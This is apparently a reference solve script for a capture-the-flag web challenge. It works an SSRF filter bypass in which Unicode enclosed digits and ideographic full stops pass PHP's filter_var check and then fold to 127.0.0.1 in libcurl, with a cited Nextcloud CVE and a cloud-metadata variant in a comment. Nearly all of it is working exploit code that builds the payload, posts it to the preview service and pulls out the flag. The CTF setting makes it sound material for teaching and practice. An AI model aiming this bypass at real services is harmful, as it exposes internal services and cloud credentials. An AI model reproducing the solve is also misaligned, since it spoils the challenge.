#!/usr/bin/env python3
"""Reference solve for web/whispers-in-the-air.

The preview service validates the host with PHP's filter_var(), which only
understands ASCII IP literals. libcurl runs IDNA/UTS-46 over the same host before
it connects, and UTS-46 folds enclosed alphanumerics and ideographic full stops
into ASCII digits and dots. The validator therefore skips the range check on a
name the fetcher turns into 127.0.0.1, and the internal vault answers /flag.

Upstream: HackerOne #1702864, CVE-2023-25162 (Nextcloud).

Usage:
  python3 solve.py                                  # local compose, vault on port 80
  python3 solve.py --app https://web-whispers-in-the-air.challs.alphabit.club:9092
"""

import argparse
import html
import re
import ssl
import urllib.parse
import urllib.request

# ①②⑦。⓪。⓪.① -> 127.0.0.1   (⑯⑨。②⑤④。⑯⑨.②⑤④ -> 169.254.169.254 in the report)
LOOPBACK = "\u2460\u2461\u2466\u3002\u24ea\u3002\u24ea.\u2460"


def preview(app, url, timeout=20.0):
    data = urllib.parse.urlencode({"url": url}).encode()
    req = urllib.request.Request(app, data=data, method="POST")
    context = ssl._create_unverified_context() if app.startswith("https://") else None
    with urllib.request.urlopen(req, timeout=timeout, context=context) as response:
        page = response.read().decode("utf-8", "replace")

    if 'class="err"' in page:
        message = re.search(r'<div class="err">.*?<span>(.*?)</span>\s*</div>', page, re.S)
        raise RuntimeError(html.unescape(message.group(1)).strip() if message else "refused")
    body = re.search(r"<pre>(.*?)</pre>", page, re.S)
    return html.unescape(body.group(1)) if body else ""


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--app", default="http://127.0.0.1:8080")
    parser.add_argument("--port", type=int, default=80, help="vault port inside the app (8081 is the fallback listener)")
    args = parser.parse_args()

    try:
        preview(args.app, f"http://127.0.0.1:{args.port}/flag")
        print("[-] plain 127.0.0.1 was not refused; unexpected")
    except RuntimeError as error:
        print(f"[1] plain 127.0.0.1:{args.port} -> {error}")

    # Port 80 needs no explicit port in the URL, which is how the rumour words it.
    authority = LOOPBACK if args.port == 80 else f"{LOOPBACK}:{args.port}"
    payload = f"http://{authority}/flag"
    body = preview(args.app, payload).strip()
    # The payload is enclosed alphanumerics; print it ASCII-escaped so the script
    # works on consoles that are not UTF-8 (e.g. Windows cp1252).
    print(f"[2] {payload.encode('unicode_escape').decode('ascii')} -> {body}")

    flag = re.search(r"Alphactf\{[^}]+\}", body)
    print(f"\nflag: {flag.group(0) if flag else 'NOT FOUND'}")
    return 0 if flag else 1


if __name__ == "__main__":
    raise SystemExit(main())
